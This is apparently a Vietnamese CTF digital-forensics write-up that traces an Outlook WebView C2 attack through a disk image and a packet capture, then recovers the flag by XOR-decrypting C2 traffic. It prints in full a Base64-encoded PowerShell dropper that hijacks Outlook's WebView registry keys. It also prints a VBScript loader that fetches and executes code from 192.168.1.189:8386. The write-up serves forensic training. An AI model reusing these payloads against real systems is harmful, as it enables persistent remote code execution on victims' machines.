---
title: "Lookout / BKISC — CTF Writeup"
date: 2026-05-15T18:00:00+07:00
categories: ["CTF Writeups"]
tags: ["CTF", "Digital Forensics"]
description: "Chall cho ta 1 file chall.ad1 . Mở bằng FTk xem có gì Khi mở image, ta thấy cấu trúc thư mục Windows, trong đó có user: C:UsersBKISC Sau khi lướt qua các folder thì ở..."
---

![image](images/001-H1OKOwX1Gl.webp)
Chall cho ta 1 file `chall.ad1`. Mở bằng FTk xem có gì

![image](images/002-ryirtuX1Gl.webp)
Khi mở image, ta thấy cấu trúc thư mục Windows, trong đó có user:` C:\Users\BKISC`
Sau khi lướt qua các folder thì ở mục Desktop có 1 file `capture.pcapng`

![image](images/003-HJcFFu71zg.webp)
Export file ra để xem bằng wireshark

![image](images/004-HJoAtuXkMx.webp)
Vì description nhắc tới một file report do nhân viên gửi, ta bắt đầu bằng cách lọc HTTP traffic:

![image](images/005-HJTzqu71fg.webp)
Trong các request HTTP, phát hiện request đáng chú ý:`GET /report.txt`
export HTTP object xem: 



> `Invoke-Command ([scriptblock]::Create([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('JAB0AGUAbQBwAFIAZQBnAEYAaQBsAGUAIAA9ACAAWwBTAHkAcwB0AGUAbQAuAEkATwAuAFAAYQB0AGgAXQA6ADoARwBlAHQAVABlAG0AcABGAGkAbABlAE4AYQBtAGUAKAApACAAKwAgACIALgByAGUAZwAiAA0ACgANAAoAJAByAGUAZwBDAG8AbgB0AGUAbgB0ACAAPQAgAEAAIgANAAoAVwBpAG4AZABvAHcAcwAgAFIAZQBnAGkAcwB0AHIAeQAgAEUAZABpAHQAbwByACAAVgBlAHIAcwBpAG8AbgAgADUALgAwADAADQAKAA0ACgBbAEgASwBFAFkAXwBDAFUAUgBSAEUATgBUAF8AVQBTAEUAUgBcAFMATwBGAFQAVwBBAFIARQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwATwBmAGYAaQBjAGUAXAAxADYALgAwAFwATwB1AHQAbABvAG8AawBcAFcAZQBiAHYAaQBlAHcAXABJAG4AYgBvAHgAXQANAAoAIgB1AHIAbAAiAD0AIgBoAHQAdABwADoALwAvADEAOQAyAC4AMQA2ADgALgAxAC4AMQA4ADkAOgA4ADMAOAA2AC8AcABsAHUAZwBpAG4ALwBzAGUAYQByAGMAaAAvACIADQAKACIAcwBlAGMAdQByAGkAdAB5ACIAPQAiAHkAZQBzACIADQAKAA0ACgBbAEgASwBFAFkAXwBDAFUAUgBSAEUATgBUAF8AVQBTAEUAUgBcAFMATwBGAFQAVwBBAFIARQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwATwBmAGYAaQBjAGUAXAAxADUALgAwAFwATwB1AHQAbABvAG8AawBcAFcAZQBiAHYAaQBlAHcAXABJAG4AYgBvAHgAXQANAAoAIgB1AHIAbAAiAD0AIgBoAHQAdABwADoALwAvADEAOQAyAC4AMQA2ADgALgAxAC4AMQA4ADkAOgA4ADMAOAA2AC8AcABsAHUAZwBpAG4ALwBzAGUAYQByAGMAaAAvACIADQAKACIAcwBlAGMAdQByAGkAdAB5ACIAPQAiAHkAZQBzACIADQAKAA0ACgBbAEgASwBFAFkAXwBDAFUAUgBSAEUATgBUAF8AVQBTAEUAUgBcAFMATwBGAFQAVwBBAFIARQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwATwBmAGYAaQBjAGUAXAAxADQALgAwAFwATwB1AHQAbABvAG8AawBcAFcAZQBiAHYAaQBlAHcAXABJAG4AYgBvAHgAXQANAAoAIgB1AHIAbAAiAD0AIgBoAHQAdABwADoALwAvADEAOQAyAC4AMQA2ADgALgAxAC4AMQA4ADkAOgA4ADMAOAA2AC8AcABsAHUAZwBpAG4ALwBzAGUAYQByAGMAaAAvACIADQAKACIAcwBlAGMAdQByAGkAdAB5ACIAPQAiAHkAZQBzACIADQAKAA0ACgBbAEgASwBFAFkAXwBDAFUAUgBSAEUATgBUAF8AVQBTAEUAUgBcAFMAbwBmAHQAdwBhAHIAZQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwAVwBpAG4AZABvAHcAcwBcAEMAdQByAHIAZQBuAHQAVgBlAHIAcwBpAG8AbgBcAEUAeAB0AFwAUwB0AGEAdABzAFwAewAyADYAMQBCADgAQwBBADkALQAzAEIAQQBGAC0ANABCAEQAMAAtAEIAMABDADIALQBCAEYAMAA0ADIAOAA2ADcAOAA1AEMANgB9AFwAaQBlAHgAcABsAG8AcgBlAF0ADQAKACIARgBsAGEAZwBzACIAPQBkAHcAbwByAGQAOgAwADAAMAAwADAAMAAwADQADQAKAA0ACgBbAEgASwBFAFkAXwBDAFUAUgBSAEUATgBUAF8AVQBTAEUAUgBcAFMAbwBmAHQAdwBhAHIAZQBcAE0AaQBjAHIAbwBzAG8AZgB0AFwAVwBpAG4AZABvAHcAcwBcAEMAdQByAHIAZQBuAHQAVgBlAHIAcwBpAG8AbgBcAEkAbgB0AGUAcgBuAGUAdAAgAFMAZQB0AHQAaQBuAGcAcwBcAFoAbwBuAGUAcwBcADIAXQANAAoAIgAxADQAMABDACIAPQBkAHcAbwByAGQAOgAwADAAMAAwADAAMAAwADAADQAKACIAMQAyADAAMAAiAD0AZAB3AG8AcgBkADoAMAAwADAAMAAwADAAMAAwAA0ACgAiADEAMgAwADEAIgA9AGQAdwBvAHIAZAA6ADAAMAAwADAAMAAwADAAMwANAAoAIgBAAA0ACgANAAoAUwBlAHQALQBDAG8AbgB0AGUAbgB0ACAALQBQAGEAdABoACAAJAB0AGUAbQBwAFIAZQBnAEYAaQBsAGUAIAAtAFYAYQBsAHUAZQAgACQAcgBlAGcAQwBvAG4AdABlAG4AdAAgAC0ARQBuAGMAbwBkAGkAbgBnACAAVQBuAGkAYwBvAGQAZQANAAoAJgAgAHIAZQBnAC4AZQB4AGUAIABpAG0AcABvAHIAdAAgACIAYAAiACQAdABlAG0AcABSAGUAZwBGAGkAbABlAGAAIgAiAA0ACgBSAGUAbQBvAHYAZQAtAEkAdABlAG0AIAAtAFAAYQB0AGgAIAAkAHQAZQBtAHAAUgBlAGcARgBpAGwAZQAgAC0ARgBvAHIAYwBlAA0ACgA='))))`


report.txt thực chất là một đoạn PowerShell đã được obfuscate bằng Base64 UTF-16LE.Sau khi decode, phần quan trọng nhất là:
```
[HKEY_CURRENT_USER\SOFTWARE\Microsoft\Office\16.0\Outlook\Webview\Inbox]
"url"="http://192.168.1.189:8386/plugin/search/"
"security"="yes"
```

Script này chỉnh registry để Outlook WebView tải nội dung từ: `http://192.168.1.189:8386/plugin/search/`.Tức là mailbox/Outlook sẽ kết nối tới server attacker.Port đáng chú ý: 8386

Tiếp tục quay lại Wireshark và lọc traffic theo port `8386`
Ta thấy nhiều request/response tới endpoint:`/plugin/search/`

![image](images/006-S1V9h_Q1fg.webp)
Dữ liệu trả về không đọc được trực tiếp, chứng tỏ traffic đã bị mã hóa
```
"QwBPAE0ATQBBAE4ARABPAHwAQgBLAEkAUwBDAA=="
HTTP/1.1 200 OK
Server: Microsoft-IIS/8.5
Content-Type: text/html; charset=UTF-8
Date: Wed, 01 Oct 2025 01:15:11 GMT
Content-Length: 68

o4WlfbKbx1xik1TgTQGeOQ||http://192.168.1.189:8386/css/dx7u7QYCSlbTbQ
```
Trong stream C2 xuất hiện một chuỗi hardcoded `o4WlfbKbx1xik1TgTQGeOQ`, được dùng làm XOR key.
tiếp theo là phân tích stage 2 tại:`http://192.168.1.189:8386/css/dx7u7QYCSlbTbQ`

```
GET /css/dx7u7QYCSlbTbQ HTTP/1.1
Accept: */*
Accept-Language: en-GB
Accept-Encoding: gzip, deflate
User-Agent: Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 10.0; WOW64; Trident/7.0; Microsoft Outlook 16.0.18925)
Host: 192.168.1.189:8386
Connection: Keep-Alive


HTTP/1.1 200 OK
Server: Microsoft-IIS/8.5
Content-Type: text/html; charset=UTF-8
Date: Wed, 01 Oct 2025 01:16:59 GMT
Cache-Control: no-store
Etag: "4eb12ed4322e70e94103cf53094057a05440f23c"
Content-Length: 1043

<html>
<head>
<meta http-equiv="Content-Language" content="en-us">
<meta http-equiv="Content-Type" content="text/html; charset=windows-1252">
<title>Outlook</title>
<style>
body {
overflow: hidden;
border: 0px;
padding: 0px;
margin: 0px;
}
</style>
<script id=clientEventHandlersVBS language=vbscript>
On Error Resume Next

Sub DownloadCacheLogic ()
		Set server_manager = window.external.OutlookApplication.CreateObject("MSXML2.ServerXMLHTTP")
		vr = Left(window.external.OutlookApplication.version,4)
		server_manager.open "GET", "http://192.168.1.189:8386/css/dx7u7QYCSlbTbQ/FxBdmVg", False
		server_manager.setRequestHeader "User-Agent", "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 10.0; WOW64; Trident/7.0; Specula; Microsoft Outlook " & vr
		server_manager.send
		rp = server_manager.ResponseText
        ExecuteGlobal rp
End Sub

Sub window_onload()
DownloadCacheLogic
End Sub
</script>
</head>
<BODY>
<OBJECT CLASSID="CLSID:0006F063-0000-0000-C000-000000000046" id="SpeculaViewID" width=100% height=100%>
</OBJECT>
</BODY>
</html>
```
Stage 2 chỉ đóng vai trò loader. Nó tạo MSXML2.ServerXMLHTTP rồi GET tiếp /css/dx7u7QYCSlbTbQ/FxBdmVg. Response được lưu vào biến rp và chạy bằng ExecuteGlobal rp, nên đây là stage VBScript tiếp theo cần follow.


Trong traffic stage 3, sau khi malware nhận command từ C2, nó gửi kết quả thực thi ngược lại server bằng request:

`POST /css/dx7u7QYCSlbTbQ HTTP/1.1
`
Body của POST có dạng một chuỗi hex được đặt trong dấu ngoặc kép:

`"3F55250908166B24175D1C0C190B..."
`
Dựa vào hàm Crypt() trong stage 3, dữ liệu này là kết quả sau khi XOR với key:

`o4WlfbKbx1xik1TgTQGeOQ`

Vì vậy ta có thể viết script tự động tìm toàn bộ chuỗi hex trong dấu ngoặc kép, rồi XOR decrypt từng đoạn.

```
import re

key = b"o4WlfbKbx1xik1TgTQGeOQ"

def xor_hex(hexdata):
    data = bytes.fromhex(hexdata)
    return bytes(
        b ^ key[i % len(key)]
        for i, b in enumerate(data)
    )

text = open("stage3.txt", "r", errors="ignore").read()

for i, m in enumerate(re.finditer(r'"([0-9A-Fa-f]{40,})"', text), 1):
    hexdata = m.group(1)
    dec = xor_hex(hexdata)

    print(f"\n===== POST {i} =====")
    print(dec.decode(errors="ignore")[:1500])
```

Có 2 nội dung đáng chú ý 

![image](images/007-rJbpvF7Jfe.webp)
![image](images/008-H1FavYQkfl.webp)
Một POST chứa nội dung của flag.py. File này có đoạn RC4 decrypt flag, nên chỉ cần lưu lại nội dung script đó và chạy 

![image](images/009-SkKlOtXyMl.webp)
Flag: BKISC{l0oK_Ou7_f0R_0u71o0k_C2!!!}
